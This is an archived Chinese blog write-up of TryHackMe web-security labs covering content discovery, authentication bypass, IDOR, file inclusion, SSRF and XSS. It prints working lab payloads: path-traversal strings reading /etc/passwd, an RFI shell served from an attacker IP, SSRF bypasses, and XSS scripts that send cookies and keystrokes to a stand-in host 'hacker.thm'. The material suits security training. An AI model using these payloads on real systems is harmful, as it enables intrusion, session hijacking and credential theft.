---
title: '[THM] Walking An Application'
author: cl1mb3r
blog_name: cl1mb3r的小站
blog_url: https://c11mb3r.github.io/
source_url: https://c11mb3r.github.io/2024/04/12/application
published_at: '2024-04-12'
archived_at: '2027-01-01'
category: 01-web-security
tags: []
summary: Walking An Application Viewing The Page Source 查看网页源代码发现首行注释，访问后边的目录。 发现第一段flag 继续向下看，发现a标签里的secret-page跟踪这个页面。 发现第二段flag
  同时发现这里的asset，跟踪访问一下。 发现第三段flag 继续向下，发现...
license: 版权归原作者所有
content_hash: sha256:e49a1bee3d67f48799827dffd409a7488ea6666f3e623c7cc5185d4ac90cc969
---

> **原文标题**：[THM] Walking An Application
> **作者 / 博客**：cl1mb3r（[cl1mb3r的小站](https://c11mb3r.github.io/)）
> **原文链接**：<https://c11mb3r.github.io/2024/04/12/application>
> **发布日期**：2024-04-12 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Walking An Application

## Viewing The Page Source

![image-20240412143405013.png](./images/01.webp)

查看网页源代码发现首行注释，访问后边的目录。

![image-20240412143506363.png](./images/02.webp)

发现第一段`flag`

![image-20240412143540836.png](./images/03.webp)

继续向下看，发现`a标签`里的`secret-page`跟踪这个页面。

![image-20240412143615885.png](./images/04.webp)

发现第二段`flag`

![image-20240412143654591.png](./images/05.webp)

同时发现这里的`asset`，跟踪访问一下。

![image-20240412143812393.png](./images/06.webp)

发现第三段`flag`

![image-20240412143842008.png](./images/07.webp)

继续向下，发现了网站框架信息。

跟踪这个框架网站。

![image-20240412144023007.png](./images/08.webp)

发现历史漏洞造成的信息泄露，这里回去尝试访问一下。

![image-20240412144133729.png](./images/09.webp)

发现最后一段`flag`

## Developer Tools - Inspector

首先打开网站的`news`界面。

![image-20240412144258712.png](./images/10.webp)

这里提示，我们访问第三段新闻获得`flag`

![image-20240412144330033.png](./images/11.webp)

我们直接打开发现，被拦截。

再这个界面，右键检查一下。

![image-20240412144413489.png](./images/12.webp)

可以看到对应的`css`中的`display`属性为`block`。

我们将这里的`block`修改为`none`

![image-20240412144458834.png](./images/13.webp)

成功访问到这个页面，获得第一个`flag`

## Developer Tools - Debugger

根据提示，访问`concat`界面，按照提示说加载页面时会有一个闪动的动画(不好意思，多次测试都没发现),然后我们修改`js`代码让他停止闪动，就能获得`flag`

![image-20240412145109380.png](./images/14.webp)

在这段代码上打上断点，重新加载。

![image-20240412145155529.png](./images/15.webp)

页面上这时，加载出`flag`

## Developer Tools - Network

根据提示，我们在`concat`界面点击`submit`按钮，追踪一下发送包。

![image-20240412145559977.png](./images/16.webp)

发现`flag`

# Content Discovery

## Manual Discovery - Robots.txt

访问`robots.txt`

发现内容如下：

```
User-agent: *
Allow: /
Disallow: /staff-portal
```

可见爬虫不可见的目录是`staff-portal`

## Manual Discovery - Favicon

这里主要提示我们，在渗透活动中，靶标的`icon`信息可能会提供一些网站框架的相关信息，需要我们注意。

访问这个网页，查看源代码

![image-20240412150501006.png](./images/17.webp)

发现`icon`信息，下载这个`icon`然后在线计算下`md5`

![image-20240412150650911.png](./images/18.webp)

在[OWASP_favicon_database](https://wiki.owasp.org/index.php/OWASP_favicon_database)查找到这个`icon`对应的框架是`cgiirc`

![image-20240412150707959.png](./images/19.webp)

## Manual Discovery - Sitemap.xml

与限制搜索引擎爬虫可以查看的内容的 `robots.txt` 文件不同，`sitemap.xml` 文件提供了网站所有者希望在搜索引擎上列出的每个文件的列表。这些有时可能包含网站中更难导航到的区域，甚至列出当前网站不再使用但仍在幕后工作的一些旧网页。

![image-20240412152115968.png](./images/20.webp)

访问这个网站的`sitemap.xml`发现了敏感文件。

## Manual Discovery - HTTP Headers

当我们向 Web 服务器发出请求时，服务器会返回各种 HTTP 标头。这些标头有时可以包含有用的信息，例如 Web 服务器中间件，操作系统，以及可能正在使用的编程/脚本语言。

我们可以以用`curl -v`这个命令完成这个操作。

![image-20240412152354181.png](./images/21.webp)

在响应包当中，发现目标服务器的操作系统`Ubuntu`，中间件是`nginx`，以及`flag`信息。

## Manual Discovery - Framework Stack

这里提示我们在信息收集的时候，要关注相关网站的框架信息。

![image-20240412153113084.png](./images/22.webp)

我们在页面查看源代码发现最后一个注释，这里说明了网站使用的框架和框架的官网，这里跟踪一下这个网页。

![image-20240412153214769.png](./images/23.webp)

这个框架的官网提供了默认的用户名和口令，我们可以回去测试一下。

![image-20240412153319202.png](./images/24.webp)

![image-20240412153330201.png](./images/25.webp)

成功登录获得`flag`

## OSINT - Google Hacking / Dorking

介绍了常见的`Google Hacking`语法

[参考文章](https://en.wikipedia.org/wiki/Google_hacking)

## OSINT - Wappalyzer

信息收集时可以用这个插件发现靶标系统的框架、CMS、编程语言等信息。

## OSINT - Wayback Machine

Wayback Machine （[https://archive.org/web/）](https://archive.org/web/%EF%BC%89) 是一个可追溯到 90 年代后期的网站历史档案。您可以搜索域名，它会向您显示该服务抓取网页并保存内容的所有时间。这项服务可以帮助发现当前网站上可能仍处于活动状态的旧页面。

这也是发现边缘资产的一种方法。

## OSINT - GitHub

要了解 GitHub，首先需要了解 Git。Git 是一个版本控制系统，用于跟踪项目中文件的更改。在团队中工作更容易，因为您可以看到每个团队成员正在编辑的内容以及他们对文件所做的更改。当用户完成更改后，他们会使用一条消息提交更改，然后将它们推送回中心位置（存储库），以便其他用户将这些更改拉取到其本地计算机。GitHub 是 Internet 上 Git 的托管版本。存储库可以设置为公共或私有，并具有各种访问控制。您可以使用 GitHub 的搜索功能查找公司名称或网站名称，以尝试找到属于您的目标的存储库。一旦被发现，您可能可以访问尚未找到的源代码、密码或其他内容。

## OSINT - S3 Buckets

S3 存储桶是 Amazon AWS 提供的一项存储服务，允许人们将文件甚至静态网站内容保存在可通过 HTTP 和 HTTPS 访问的云中。文件的所有者可以设置访问权限，使文件公开、私有甚至可写。有时，这些访问权限设置不正确，并且无意中允许访问不应向公众提供的文件。S3 存储桶的格式为 http（s）：//{name}.s3.amazonaws.com 其中 {name} 由所有者决定，例如 [tryhackme-assets.s3.amazonaws.com](http://tryhackme-assets.s3.amazonaws.com)。可以通过多种方式发现 S3 存储桶，例如在网站的页面源、GitHub 存储库中查找 URL，甚至自动执行该过程。一种常见的自动化方法是使用公司名称，后跟 {name}-assets、{name}-www、{name}-public、{name}-private 等常用术语。

(没用过不了解。。。)

## Automated Discovery

目录遍历这边常用的工具是，国产的`dirsearch`

![image-20240412154723575.png](./images/26.webp)

这个`m`开头的扫不到，字典里没有这个。。。。

# Subdomain Enumeration

这里主要说，在渗透活动中子域名枚举，可以帮助我们扩大攻击面，来尝试和发现更多的潜在漏洞。

三种不同的子域名枚举方式：

Brute Force(暴力破解)、OSINT(开源情报)、VirtualBox(虚拟主机)

## OSINT - SSL/TLS Certificates

当 CA（证书颁发机构）为域创建 SSL/TLS（安全套接字层/传输层安全性）证书时，CA 将参与所谓的“证书透明度 （CT） 日志”。这些是为域名创建的每个 SSL/TLS 证书的可公开访问日志。证书透明度日志的目的是阻止使用恶意证书和意外制作的证书。我们可以利用这项服务来发现属于某个域的子域，<https://crt.sh> 和 <https://ui.ctsearch.entrust.com/ui/ctsearchui> 等网站提供了一个可搜索的证书数据库，显示当前和历史结果。

![image-20240412155425197.png](./images/27.webp)

我们可以在这个网站上查询到，`2020-12-26`注册的子域名是`store.tryhackme.com`

## OSINT - Search Engines

搜索引擎包含指向超过十亿个网站的数万亿个链接，这可能是寻找新子域的绝佳资源。在 Google 等网站上使用高级搜索方法（例如 site： filter）可以缩小搜索结果范围。例如，“-site:www.domain.com site：*.domain.com”将仅包含指向域名 [domain.com](http://domain.com) 的结果，但会排除任何指向 [www.domain.com](http://www.domain.com) 的链接;因此，它只向我们显示属于 [domain.com](http://domain.com) 的子域名。

例如：

我们可以在`Google`中搜索

```
-site:www.tryhackme.com site:*.tryhackme.com
```

这样就找到了`tryhackme`的子域名。

## DNS Bruteforce

暴力破解 DNS（域名系统）枚举是从常用子域的预定义列表中尝试数十个、数百个、数千个甚至数百万个不同的可能子域的方法。由于此方法需要许多请求，因此我们使用工具将其自动化以加快流程。

## OSINT - Sublist3r

为了加快 OSINT 子域发现的过程，我们可以借助 Sublist3r 等工具自动执行上述方法。

## Virtual Hosts

某些子域并不总是托管在可公开访问的 DNS 结果中，例如 Web 应用程序或管理门户的开发版本。相反，DNS 记录可以保存在私有 DNS 服务器上，也可以记录在开发人员的机器上的 /etc/hosts 文件（或 Windows 用户的 c：windowssystem32driversetchosts 文件）中，该文件将域名映射到 IP 地址。

由于当从客户端请求网站时，Web 服务器可以从一台服务器托管多个网站，因此服务器知道客户端希望从 Host 标头中获取哪个网站。我们可以通过对主机标头进行更改并监视响应来利用它，以查看我们是否发现了一个新网站。

与DNS Bruteforce一样，我们可以通过使用常用子域的单词列表来自动执行此过程。

# Authentication Bypass

## Username Enumeration

用户名枚举，首先从官网的攻击机上边扒下来他的字典(不知道为什么他给的github里边没有这个wordlist)

放到`BP`里边爆破一下。

![image-20240412165807428.png](./images/28.webp)

发现三个注册用户`simon`,`steve`，`robert`

## Brute Force

依旧是放到`BP`中爆破。

这里得到`steve/thunder`

## Logic Flaw

有时身份验证过程包含逻辑缺陷。逻辑缺陷是指应用程序的典型逻辑路径被黑客绕过、绕过或操纵。逻辑缺陷可能存在于网站的任何区域。

这个例题比较有意思，这里复现一下。

首先注册一个自己的账号。

![image-20240412174853879.png](./images/29.webp)

这里会获得一个自己的邮箱账号。

然后已知`robert`的邮箱账号是`robert@acmeitsupport.thm`

我们尝试重置一下`robert`的账户密码。

![image-20240412175107659.png](./images/30.webp)

这里`post`里边添加一个`email`字段指向自己的邮箱账号。（！！卧槽，居然是改这里，为什么不改GET后边的Email啊！！！）。

这样登上自己邮箱账户，就能看到这个`robert`的重置账号信息。

![image-20240412175251305.png](./images/31.webp)

访问这个`url`就能登录`robert`的账户，进而发现`flag`

## Cookie Tampering

在在线会话期间检查和编辑 Web 服务器设置的 cookie 可能会产生多种结果，例如未经身份验证的访问、访问其他用户帐户或提升的权限。

![image-20240412180142091.png](./images/32.webp)

按提示修改`cookie`就能拿到`flag`

# IDOR

这洞挖到都没地方收。。。

IDOR 代表不安全的直接对象引用，是一种访问控制漏洞。

当 Web 服务器接收用户提供的输入以检索对象（文件、数据、文档）时，可能会发生此类漏洞，对输入数据的信任过多，并且未在服务器端进行验证以确认请求的对象属于请求它的用户。

## An IDOR Example

假设您刚刚注册了在线服务，并且想要更改您的个人资料信息。您单击的链接将转到 [http://online-service.thm/profile?user_id=1305，您可以看到您的信息。](http://online-service.thm/profile?user_id=1305%EF%BC%8C%E6%82%A8%E5%8F%AF%E4%BB%A5%E7%9C%8B%E5%88%B0%E6%82%A8%E7%9A%84%E4%BF%A1%E6%81%AF%E3%80%82)

好奇心占了上风，你尝试将user_id值更改为 1000 （[http://online-service.thm/profile?user_id=1000），令你惊讶的是，你现在可以看到另一个用户的信息。您现在发现了一个](http://online-service.thm/profile?user_id=1000%EF%BC%89%EF%BC%8C%E4%BB%A4%E4%BD%A0%E6%83%8A%E8%AE%B6%E7%9A%84%E6%98%AF%EF%BC%8C%E4%BD%A0%E7%8E%B0%E5%9C%A8%E5%8F%AF%E4%BB%A5%E7%9C%8B%E5%88%B0%E5%8F%A6%E4%B8%80%E4%B8%AA%E7%94%A8%E6%88%B7%E7%9A%84%E4%BF%A1%E6%81%AF%E3%80%82%E6%82%A8%E7%8E%B0%E5%9C%A8%E5%8F%91%E7%8E%B0%E4%BA%86%E4%B8%80%E4%B8%AA) IDOR 漏洞！理想情况下，应该进行检查

注册账号并登录

![image-20240412181202663.png](./images/33.webp)

在`Your Account`这里发现了可疑`api`

将后边的`id=15`修改为`id=1`发现了一号用户的敏感信息

![image-20240412181310422.png](./images/34.webp)

修改成其他数字，都能看到对应用户的相关信息。

# File Include

## introduction

### What is File inclusion?

这个介绍写的还是不错的，简单翻译一下。

有时候，我们会遇到一些web程序，需要通过参数来获得给定系统中一些文件包括图片、静态文字的访问权限。参数是附加到 URL 的查询参数字符串，可用于检索数据或根据用户输入执行操作。下图分解了 URL 的基本部分。

![image-20240412182619123.png](./images/35.webp)

我们讨论一下，当一个用户从web服务器来请求文件访问的情况。首先，用户向包含需要展示的文件的服务器发送一个`HTTP`请求。比如，如果一个用户想要通过服务器访问他们的`CV`，他们可以发送一个类似于`http://webapp.thm/get.php?file=userCV.pdf`的请求，其中`file`这个参数的值`userCv.pdf`就是用户需要访问的文件。

![image-20240412183148837.png](./images/36.webp)

### Why do File inclusion vulnerabilities happen?

文件包含漏洞通常在各种编程语言中被发现和利用，用于 Web 应用程序（例如编写和实现不佳的 PHP）。这些漏洞的主要问题是输入验证，其中用户输入未经过清理或验证，由用户控制。当输入未经过验证时，用户可以将任何输入传递给函数，从而导致漏洞。

### What is the risk of File inclusion?

默认情况下，攻击者可以利用文件包含漏洞泄露数据，例如代码、凭据或与 Web 应用程序或操作系统相关的其他重要文件。此外，如果攻击者可以通过任何其他方式将文件写入服务器，则可以同时使用文件包含来获得远程命令执行 （RCE）。

## Path Traversal

路径遍历也称为目录遍历，web安全漏洞允许攻击者读取操作系统资源，例如运行应用程序的服务器上的本地文件。攻击者通过操纵和滥用web应用程序的URL来定位和访问存储在应用程序根目录之外的文件或目录，从而利用此漏洞。

当用户的输入被传递给PHP中的file_get_contents等函数时，就会出现路径遍历漏洞。需要注意的是，函数并不是导致漏洞的主要因素。通常，输入验证或过滤不力是导致该漏洞的原因。在PHP中，您可以使用file_get_contents来读取文件的内容。

![image-20240412211818377.png](./images/37.webp)

常见敏感文件：

| **Location** | **Description** |
| --- | --- |
| /etc/issue | contains a message or system identification to be printed before the login prompt. |
| /etc/profile | controls system-wide default variables, such as Export variables, File creation mask (umask), Terminal types, Mail messages to indicate when new mail has arrived |
| /proc/version | specifies the version of the Linux kernel |
| /etc/passwd | has all registered user that has access to a system |
| /etc/shadow | contains information about the system's users' passwords |
| /root/.bash_history | contains the history commands for root user |
| /var/log/dmessage | contains global system messages, including the messages that are logged during system startup |
| /var/mail/root | all emails for root user |
| /root/.ssh/id_rsa | Private SSH keys for a root or any known valid user on the server |
| /var/log/apache2/access.log | the accessed requests for Apache webserver |
| C:\boot.ini | contains the boot options for computers with BIOS firmware |

## Local File Inclusion - LFI

本地文件包含漏洞的产生，主要是由于开发者缺少安全意识。对于`PHP`语言`include`,`require`,`include_once`,`require_once`经常会造成本地文件包含漏洞。

假设现在有一个web应用提供了两种语言，并且用户可以在`EN`和`AR`之间切换。

```php
<?PHP
	include($_GET["lang"]);
?>
```

上面的`PHP`代码通过URL参数`lang`使用`GET`请求来包含页面的文件。可以通过发送以下HTTP请求来完成调用，如下所示：`http://webapp.thm/index.php?lang=EN.php`加载英文页或`http://webapp.thm/index.php?lang=AR.php`要加载阿拉伯语页面，其中`EN.php`和`AR.php`文件位于同一目录中。

理论上说，如果上边的代码没有任何的过滤，那么我们通过这个代码访问和展示服务器上的任何可读文件。

我们可以尝试`http://webapp.thm/get.php?file=/etc/passwd`

在这种情况下，因为`include`没有任何指定目录，而且没有任何输入的校验，我们可以通过这种方式读取到`/etc/passwd`。

将这个代码升级一下。

```php
<?PHP
	include("languages/". $_GET['lang']);
?>
```

在上面的代码中，开发人员决定使用`include`函数仅通过`lang`参数调用`languages`目录中的`PHP`页面。
如果没有输入验证，攻击者可以通过将`lang`输入替换为其他操作系统敏感文件（如`/etc/passwd`）来操纵URL。
同样，有效负载看起来类似于路径遍历，但`include`函数允许我们将任何调用的文件包含到当前页面中。以下将是该漏洞：
`http://webapp.thm/index.php?lang=../../../../etc/passwd`

![image-20240412214253235.png](./images/38.webp)

payload:

```shell
/etc/passwd
```

![image-20240412214344148.png](./images/39.webp)

先随便输入一串内容，观察报错`include(includes/123)`

这里暗示，我们现在在一个指定目录`includes`里边，那么我们需要借助目录遍历的方法，读取`/etc/passwd`。

![image-20240412214515106.png](./images/40.webp)

payload：

```
../../../../etc/passwd
```

## Local File Inclusion - LFI #2

这里我们学习几种bypass`的方法

### lab3

![image-20240412214742979.png](./images/41.webp)

首先第一个，输入`123`，发现报错为`inclued(includes/123.php)`，我们猜测这里后台自动为我们的输入添加了`php`的后缀，第二个关键信息为我们现在正在`/var/www/html/lab3.php`这个目录内。

![image-20240412215424870.png](./images/42.webp)

这里我们可以用`%00`截断后缀(BP发包即可)。

`%00`截断在`PHP 5.3.4`以上被修复

### lab4

这里过滤了`/etc/passwd`这个敏感文件，首先我们可以用类似上题的`%00`截断进行绕过。

![image-20240412220107357.png](./images/43.webp)

第二种方法是我们可以用`../../../../etc/passwd/.`这种形式绕过。

![image-20240412220157357.png](./images/44.webp)

这里借助`cd ..`解释下这个`poc`

如果我们输入命令`cd ..`那么我们会回退到上一个文件夹，但是如果我们输入命令`cd .`那么我们还是停留在当前这个文件夹。同样的，如果我们尝试`/etc/passwd/..`那么我么将会打开`/etc/`文件夹，但是我们如果尝试`/etc/passwd/.`那么我们还是会在`/ect/passwd`这里。

### lab5

![image-20240412221146157.png](./images/45.webp)

发现这里过滤了`../`这个关键字，我们可以双写绕过。

![image-20240412223946626.png](./images/46.webp)

payload:

```
..././..././..././..././etc/passwd
```

### lab6

![image-20240412224614232.png](./images/47.webp)

这里发现过滤，只能读取`THM-profile`内的文件，也就是我们的`poc`当中必须包含`THM-profile`

![image-20240412225510582.png](./images/48.webp)

payload：

```
THM-profile../../../../../etc/passwd
```

## Remote File Inclusion - RFI

远程文件包含 （RFI） 是一种将远程文件包含在易受攻击的应用程序中的技术。与 LFI 一样，RFI 发生在对用户输入进行不当审查时，允许攻击者将外部 `URL` 注入 `include` 函数。`RFI` 的一个要求是需要打开`allow_url_fopen`选项。

RFI 的风险高于 LFI，因为 RFI 漏洞允许攻击者在服务器上获得远程命令执行 （RCE）。RFI 攻击成功的其他后果包括：

- 敏感信息泄露
- XSS
- DOS

外部服务器必须与应用程序服务器通信才能成功进行 `RFI` 攻击，攻击者在其服务器上托管恶意文件。然后通过`HTTP`请求将恶意文件注入`include`函数，恶意文件的内容在易受攻击的应用服务器上执行。

下图是成功进行 `RFI` 攻击的步骤示例！假设攻击者在自己的服务器上托管了一个 `PHP` 文件 `http://attacker.thm/cmd.txt` `cmd.txt`其中包含打印消息 `Hello THM`。

```php
<?PHP echo "Hello THM"; ?>
```

首先，攻击者注入恶意`URL`，该 `URL` 指向攻击者的服务器，例如 `http://webapp.thm/index.php?lang=http://attacker.thm/cmd.txt`。如果没有输入验证，则恶意 `URL`将传递到 `include` 函数中。接下来，Web 应用服务器将向恶意服务器发送 `GET` 请求以获取文件。因此，Web 应用程序将远程文件包含在 `include` 函数中，以在页面内执行 `PHP` 文件并将执行内容发送给攻击者。在我们的例子中，当前页面某处必须显示 `Hello THM` 消息。

## Remediation

1. 使用最新版本更新系统和服务，包括 Web 应用程序框架。
2. 关闭 PHP 错误以避免泄露应用程序的路径和其他可能泄露的信息。
3. Web 应用程序防火墙 （WAF） 是帮助缓解 Web 应用程序攻击的不错选择。
4. 如果您的 Web 应用不需要某些会导致文件包含漏洞的 `PHP` 功能，请禁用它们，例如打开`allow_url_fopen`和`allow_url_include`。
5. 仔细分析 Web 应用程序，只允许有需要的协议和 PHP 包装器。
6. 永远不要相信用户输入，并确保针对文件包含实现适当的输入验证。
7. 对文件名和位置实施白名单以及黑名单。

## Challenge

### challenge 1

![image-20240413122329454.png](./images/49.webp)

提示需要用`POST`发包。

pyload：

```
file=../../../../etc/flag1
```

![image-20240413122433204.png](./images/50.webp)

### change2

这里的文件包含漏洞发生在`cookie`里边，并且需要`%00`截断。

payload:

```
cookie:../../../../etc/flag2%00
```

### change3

这里是`POST`发包并且`%00`截断

![image-20240413124036166.png](./images/51.webp)

### change4

这是一个远程文件包含的测试。

首先我们在本地攻击机生成一个`shell.php`

```php
<?php system('hostname');?>
```

然后我们在本地开启`http`服务

![image-20240413124859217.png](./images/52.webp)

远程文件包含

payload:

```
http://10.13.55.152:8000/shell.php
```

![image-20240413124938502.png](./images/53.webp)

# Intro to SSRF

## What is an SSRF?

### **What is an SSRF?**

SSRF 代表 服务器端请求伪造。这是一个漏洞，允许恶意用户导致 Web 服务器对攻击者选择的资源发出额外或编辑的 HTTP 请求。

### **Types of SSRF**

SSRF 漏洞有两种类型;第一种是常规 SSRF，其中数据返回到攻击者的屏幕。第二个是 `Blind SSRF` 漏洞，其中发生了 SSRF，但没有将任何信息返回到攻击者的屏幕。

### **What's the impact?**

- 进入未经授权的区域。
- 访问客户/组织数据。
- 能够扩展到内部网络。
- 显示身份验证令牌/凭据。

## Finding an SSRF

![image-20240413130528203.png](./images/54.webp)

## Defeating Common SSRF Defenses

更精通安全的开发人员意识到 SSRF 漏洞的风险，可以在其应用程序中实施检查，以确保请求的资源符合特定规则。通常有两种方法，拒绝列表(黑名单)或允许列表(白名单)。

### **Deny List**

Web 应用程序可以使用拒绝列表来保护敏感的端点、IP 地址或域不被公众访问，同时仍允许访问其他位置。限制访问的特定端点是 `localhost`，它可能包含服务器性能数据或其他敏感信息，因此 `localhost` 和 `127.0.0.1` 等域名将出现在黑名单当中。

攻击者可以使用替代的 localhost 引用。例如，`0`,`0.0.0.0`,`0000`,`127.1`,`123.*.*.*`,`2130706433`,`017700000001`或者具有解析为 IP 地址 127.0.0.1 的 DNS 记录的子域，例如 [127.0.0.1.nip.io](http://127.0.0.1.nip.io)。

### Allow List

例如参数中使用的 URL 必须以 `https://website.thm`开头的规则。攻击者可以通过在攻击者的域名上创建子域（如 `https://website.thm.attackers-domain.thm`）来快速规避此规则。应用程序逻辑现在将允许此输入，并允许攻击者控制内部 HTTP 请求。

### **Open Redirect**

开放重定向是服务器上的一个端点，网站访问者在其中自动重定向到另一个网站地址。以链接`https://website.thm/link?url=https://tryhackme.com` 为例。创建此端点是为了记录访问者出于广告/营销目的点击此链接的次数。但想象一下，存在一个潜在的 SSRF 漏洞，该漏洞具有严格的规则，仅允许以`https://website.thm/` 开头的 URL。攻击者可利用上述功能将内部 HTTP 请求重定向到攻击者选择的域。

## SSRF Practical

这里告诉我们存在一个`/private`目录，但是我们无法直接访问。

![image-20240413133556965.png](./images/55.webp)

尝试各种方法无法绕过，这里一般情况都要考虑`SSRF`。

这里提示我们访问`/customers/new-account-page`这个目录。

![image-20240413133731384.png](./images/56.webp)

我们可以在这里为自己选择头像。

我们随便选择一个头像，跟踪一下前端代码。

![image-20240413133831648.png](./images/57.webp)

猜测这里通过`url`访问了后台的图片资源，我们切换成这个头像看一下。

![image-20240413133913537.png](./images/58.webp)

现在我们的头像已经变成我们选定的那个，这里再次跟踪下前端代码。

![image-20240413133950501.png](./images/59.webp)

发现这里接受了这个图像的`base64`编码。

这里我们考虑将请求的`url`替换成`/private`，进而访问这个网页的内容。

![image-20240413134059566.png](./images/60.webp)

这里修改前端代码后，选择这个头像。

![image-20240413134129376.png](./images/61.webp)

但是这里发现被过滤了。

我们修改`poc`为`x/../private`

![image-20240413134304302.png](./images/62.webp)

![image-20240413134321528.png](./images/63.webp)

更改之后，发现我们的头像这个地方一片空白，我们跟踪下这个图片的内容。

```
base64,VEhNe1lPVV9XT1JLRURfT1VUX1RIRV9TU1JGfQ==
THM{YOU_WORKED_OUT_THE_SSRF}
```

# Intro to Cross-site Scripting

跨站点脚本，在网络安全社区中更广为人知的是 `XSS`，被归类为一种注入攻击，其中恶意 `JavaScript` 被注入到 `Web` 应用程序中，目的是由其他用户执行。

## XSS Payloads

### **Proof Of Concept:**

这是最简单的有效载荷，您只想证明您可以在网站上实现XSS。这通常是通过在页面上弹出一个带有字符串文本的警告框来实现的，例如

```html
<script>alert('XSS');</script>
```

### **Session Stealing:**

用户会话的详细信息，如登录令牌，通常保存在目标机器上的cookie中。下面的JavaScript获取目标的cookie，base64对cookie进行编码以确保成功传输，然后将其发布到黑客控制下的网站上进行记录。一旦黑客拥有这些cookie，他们就可以接管目标的会话并作为该用户登录。

```html
<script>fetch('https://hacker.thm/steal?cookie=' + btoa(document.cookie));</script>
```

### **Key Logger:**

以下代码充当钥匙记录器。这意味着你在网页上键入的任何内容都将被转发到黑客控制下的网站。如果网站的有效负载安装在接受的用户登录或信用卡详细信息上，这可能会造成非常大的破坏。

```html
<script>document.onkeypress = function(e) { fetch('https://hacker.thm/log?key=' + btoa(e.key) );}</script>
```

### **Business Logic:**

这个有效载荷比上面的例子要具体得多。这将是关于调用特定的网络资源或JavaScript函数。例如，想象一个用于更改用户电子邮件地址的JavaScript函数`user.changeEmail()`。您的有效载荷可能如下所示：

```html
<script>user.changeEmail('attacker@hacker.thm');</script>
```

现在帐户的电子邮件地址已经更改，攻击者可能会执行重置密码攻击。

## Reflected XSS

一个网站，如果您输入了错误的输入，就会显示一条错误消息。错误消息的内容取自查询字符串中的错误参数，并直接构建到页面源中。

![image-20240413140327579.png](./images/64.webp)

应用程序不检查错误参数的内容，这允许攻击者插入恶意代码。

![image-20240413140402409.png](./images/65.webp)

![image-20240413140419264.png](./images/66.webp)

### **Potential Impact**

攻击者可以向潜在的受害者发送链接或将其嵌入到另一个网站上的iframe中，该网站包含JavaScript负载，让他们在浏览器上执行代码，从而可能泄露会话或客户信息。

### **How to test for Reflected XSS**

- URL查询字符串中的参数
- URL文件路径
- 有时HTTP标头（尽管在实践中不太可能被利用）

## Stored XSS

假设这样一个场景，有允许用户发表评论的博客网站。不幸的是，这些评论没有被检查是否包含`JavaScript`或过滤掉任何恶意代码。如果我们现在发布一条包含`JavaScript`的评论，它将被存储在数据库中，并且现在访问文章的每个其他用户都将在他们的浏览器中运行`JavaScript`。

![image-20240413143450272.png](./images/67.webp)

### **Potential Impact:**

恶意`JavaScript`可以将用户重定向到另一个网站，窃取用户的会话`cookie`，或在作为访问用户时执行其他网站操作。

### **How to test for Stored XSS:**

经常存在漏洞的位置：

- 博客上的评论
- 用户配置文件信息
- 网站列表

有时，开发人员认为限制客户端上的输入值就足够了，因此将值更改为web应用程序所不期望的值是发现存储的`XSS`的一个很好的来源，例如，一个期望下拉菜单中的整数的年龄字段，但相反，您可以手动发送请求，而不是使用允许您尝试恶意有效负载的表单

## DOM Based XSS

[参考文章](http://www.mi1k7ea.com/2019/06/25/%E6%B5%85%E6%9E%90DOM%E5%9E%8BXSS/)

### **What is the DOM?**

`DOM`代表文档对象模型，是`HTML`和`XML`文档的编程接口。它表示页面，以便程序可以更改文档结构、样式和内容。网页是一个文档，该文档可以显示在浏览器窗口中，也可以作为`HTML`源显示。下面显示了`HTML DOM`的图表。

![image-20240413144223907.png](./images/68.webp)

### **Exploiting the DOM**

基于`DOM`的`XSS`是`JavaScript`直接在浏览器中执行的地方，而无需加载任何新页面或将数据提交给后端代码。当网站`JavaScript`代码作用于输入或用户交互时，就会执行。

### **Example Scenario**

网站的`JavaScript`从`window.location.hash`参数中获取内容，然后将其写入当前查看部分的页面。哈希的内容不会被检查是否有恶意代码，攻击者可以将自己选择的`JavaScript`注入网页。

### **How to test for Dom Based XSS:**

基于`DOM`的`XSS`可能很难测试，并且需要一定的`JavaScript`知识才能阅读源代码。您需要查找访问攻击者可以控制的某些变量的代码部分，例如`“window.location.x”`参数。

当你找到这些代码后，你需要看看它们是如何处理的，以及这些值是否被写入网页的`DOM`或传递给不安全的`JavaScript`方法，如`eval()`。

## Blind XSS

`Blind XSS`类似于存储的`XSS`，因为您的有效负载存储在网站上供其他用户查看，但在这种情况下，您无法看到有效负载工作，也无法首先对自己进行测试。

### **Example Scenario:**

一个网站有一个联系表格，你可以在那里给员工发信息。消息内容不会被检查是否有任何恶意代码，这使得攻击者可以输入他们想要的任何内容。然后，这些消息会变成支持票，工作人员可以在私人门户网站上查看。

### **Potential Impact:**

使用正确的有效负载，攻击者的`JavaScript`可以回调攻击者的网站，从而显示员工门户网站的`URL`、员工的`cookie`，甚至是正在查看的门户网站页面的内容。现在，攻击者可能会劫持该工作人员的会话，并可以访问私人门户网站。

### **How to test for Blind XSS:**

在测试Blind XSS漏洞时，您需要确保您的负载具有回调（通常是HTTP请求）。通过这种方式，您可以知道代码是否以及何时被执行。

## Perfecting your payload

### level 1

```
<script>alert('THM');</script>
```

### level 2

这里需要`">`来闭合一下前边`input`标签，然后插入我们的恶意代码。

```
"><script>alert('THM')</script>
```

### level 3

这里用`</textarea>`标签闭合一下，然后插入恶意代码。

```
</textarea><script>alert('THM')</script>
```

### level 4

![image-20240413151104465.png](./images/69.webp)

这里随便测试一下，发现我们输入的内容被写入到了这个地方。

payload

```
';alert('THM');//
```

这里用单引号和分号闭合上一条命令，然后插入我们的恶意命令，然后用`//`注释后边的内容。

![image-20240413151340837.png](./images/70.webp)

### level 5

好像是`ban`了`<script>`标签，这里用`<img>`标签绕过，当然需要`</h2>`闭合一下。

payload:

```
</h2><img src=x onerror=alert('THM')>
```

### level 6

payload：

```
/images/cat.jpg" onload="alert('THM');
```

## Practical Example (Blind XSS)

看一下这个地方的例子。

首先，我们注册账户，登录之后在`Support Tickets`这里可以发布一些内容，然后会被网站存储，那么我们考虑是不是存在存储`xss`。

预期解：

我们发布一个内容，点击查看之后，查看源代码。

![image-20240413153050706.png](./images/71.webp)

发现我们的内容被写入到`<textarea>`这里。

那么我们可以用

```
</textarea><script>alert('xss')</script>
```

造成`XSS`

![image-20240413153200812.png](./images/72.webp)

我们点击刚才编写的恶意内容，就会触发`xss`

非预期：

这里发现除了这个文件内容可以触发`xss`，其实这个文章内容的标题也可以触发`xss`，而且这个是`0 click`的`xss`按说利用价值更高。

![image-20240413153332087.png](./images/73.webp)

我们发现这里，我们写入的标签被包含在了`<td>`标签内。

我们尝试

```
</td><script>alert(1)</script>
```

触发`xss`

![image-20240413153435726.png](./images/74.webp)

我们可以看到直接被触发。

